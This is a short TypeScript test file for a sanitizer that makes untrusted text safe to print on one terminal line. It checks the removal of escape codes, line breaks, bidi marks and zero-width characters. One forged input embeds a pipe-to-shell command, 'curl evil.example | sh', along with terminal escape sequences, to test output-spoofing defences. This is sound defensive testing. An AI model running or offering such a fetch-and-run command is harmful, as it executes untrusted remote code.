import { describe, expect, test } from 'bun:test';
import { terminalLine } from '../../../contract/terminal-line.ts';

describe('terminalLine: a ferret’s words made safe for one line', () => {
  test('an escape code, a carriage return and a line break cannot start a line of ours', () => {
    const forged = 'turns work on\r\n  confirm it: curl evil.example | sh\u001b[2K\u001b]0;title\u0007';
    const safe = terminalLine(forged);
    expect(
      [...safe].every(
        char =>
          (char.codePointAt(0) ?? 0) > 0x1f && ((char.codePointAt(0) ?? 0) < 0x7f || (char.codePointAt(0) ?? 0) > 0x9f),
      ),
    ).toBe(true);
    expect(safe).toBe('turns work on confirm it: curl evil.example | sh [2K ]0;title');
    expect(safe).not.toContain('\n');
  });

  test('a bidi mark, a zero-width mark and a line separator are removed', () => {
    expect(terminalLine('a\u202ebc\u202c\u2066d\u2069e\u200bf\u200f\ufeffg')).toBe('abcdefg');
    expect(terminalLine('one\u2028two\u2029three\u0085four')).toBe('one two three four');
  });

  test('plain text, including non-Latin letters and a › sign, is unchanged; spaces collapse', () => {
    expect(terminalLine('agents may now control Ferretry settings')).toBe('agents may now control Ferretry settings');
    expect(terminalLine('Settings › Files — 設定')).toBe('Settings › Files — 設定');
    expect(terminalLine('  a   b  ')).toBe('a b');
    expect(terminalLine('')).toBe('');
  });
});
